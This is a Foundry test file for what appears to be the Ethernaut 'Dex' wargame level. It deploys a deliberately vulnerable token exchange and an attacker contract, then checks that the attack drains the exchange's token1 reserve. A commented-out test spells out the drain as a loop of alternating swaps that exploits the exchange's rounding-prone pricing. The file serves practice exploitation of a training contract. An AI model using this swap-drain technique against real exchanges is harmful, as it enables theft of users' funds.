//SPDX-License-Identifier: MIT

pragma solidity ^0.8.0;

import {Test, console} from "forge-std/Test.sol";
import {Dex} from "../src/Dex.sol";
import {SwappableToken} from "../src/Dex.sol";
import {AttackDex} from "../src/AttackDex.sol";
import {DeployDex} from "../script/DeployDex.s.sol";

contract TestDex is Test {
    Dex dex;
    AttackDex aDex;
    DeployDex deployer;
    SwappableToken _token1;
    SwappableToken _token2;

    address owner = makeAddr("owner");
    address spider = makeAddr("spider");

    uint256 constant INITIAL_SUPPLY = 110;

    function setUp() public {
        deployer = new DeployDex();

        dex = deployer.run();

        vm.startPrank(owner);
        _token1 = new SwappableToken(address(dex), "swToken1", "sT1", INITIAL_SUPPLY);
        _token1.approve(owner, address(dex), INITIAL_SUPPLY);

        _token2 = new SwappableToken(address(dex), "swToken2", "sT2", INITIAL_SUPPLY);
        _token2.approve(owner, address(dex), INITIAL_SUPPLY);
        vm.stopPrank();

        vm.startPrank(spider);
        aDex = new AttackDex(SwappableToken(_token1), SwappableToken(_token2), Dex(dex));
        vm.stopPrank();

        vm.startPrank(owner);
        dex.setTokens(address(_token1), address(_token2));
        dex.addLiquidity(address(_token1), 100);
        dex.addLiquidity(address(_token2), 100);

        _token1.transfer(address(aDex), 10);
        _token2.transfer(address(aDex), 10);
        vm.stopPrank();

        vm.prank(spider);
        dex.approve(address(dex), 100);
    }

    //Helper function
    function amount_to() public view returns (uint256) {
        if (
            (_token1.balanceOf(spider) == 10 || _token1.balanceOf(spider) > _token2.balanceOf(spider))
                && (_token1.balanceOf(spider) < _token1.balanceOf(address(dex)))
        ) {
            return _token1.balanceOf(spider);
        } else if (
            (_token2.balanceOf(spider) == 10 || _token2.balanceOf(spider) > _token1.balanceOf(spider))
                && (_token2.balanceOf(spider) < _token2.balanceOf(address(dex)))
        ) {
            return _token2.balanceOf(spider);
        } else {
            return
                (_token1.balanceOf(address(dex)) * _token2.balanceOf(address(dex))) / (_token1.balanceOf(address(dex)));
        }
    }

    function test_all_balanceOfToken() public {
        //Arrange //Act
        uint256 token1_balanceOf_aDex = _token1.balanceOf(address(aDex));
        uint256 token2_balanceOf_aDex = _token2.balanceOf(address(aDex));
        uint256 token1_balanceOf_DEX = _token1.balanceOf(address(dex));
        uint256 token2_balanceOf_DEX = _token2.balanceOf(address(dex));
        //Assert
        assertEq(token1_balanceOf_aDex, 10);
        assertEq(token2_balanceOf_aDex, 10);

        assertEq(token1_balanceOf_DEX, 100);

        assertEq(token2_balanceOf_DEX, 100);
    }

    // function test_drain_Dextoken1() public {
    //     //Arrange
    //     uint256 initial_balance_ofDexToken1 = _token1.balanceOf(address(dex));
    //     uint256 initial_balance_ofSpiderToken1 = _token1.balanceOf(spider);
    //     //Act
    //     vm.startPrank(spider);
    //     while (
    //         (_token1.balanceOf(address(dex)) > 0) &&
    //         (_token2.balanceOf(address(dex)) > 0)
    //     ) {
    //         uint256 amount = amount_to();
    //         dex.swap(address(_token1), address(_token2), amount);
    //         amount = amount_to();
    //         dex.swap(address(_token2), address(_token1), amount);
    //     }
    //     vm.stopPrank();
    //     uint256 final_balanceOfDexToken1 = _token1.balanceOf(address(dex));
    //     uint256 final_balanceOfSpiderToken1 = _token1.balanceOf(spider);
    //     //Assert
    //     console.log(final_balanceOfDexToken1);
    //     assertEq(final_balanceOfDexToken1, 0);
    // }

    function test_drain_Dextoken1_using_contract() public {
        uint256 initial_balance_ofDexToken1 = _token1.balanceOf(address(dex));
        uint256 initial_balance_ofSpiderToken1 = _token1.balanceOf(address(aDex));
        vm.startPrank(spider);
        aDex.attack();
        vm.stopPrank();
        uint256 final_balanceOfDexToken1 = _token1.balanceOf(address(dex));
        uint256 final_balanceOfSpiderToken1 = _token1.balanceOf(address(aDex));
        assertEq(final_balanceOfDexToken1, 0);
    }
}
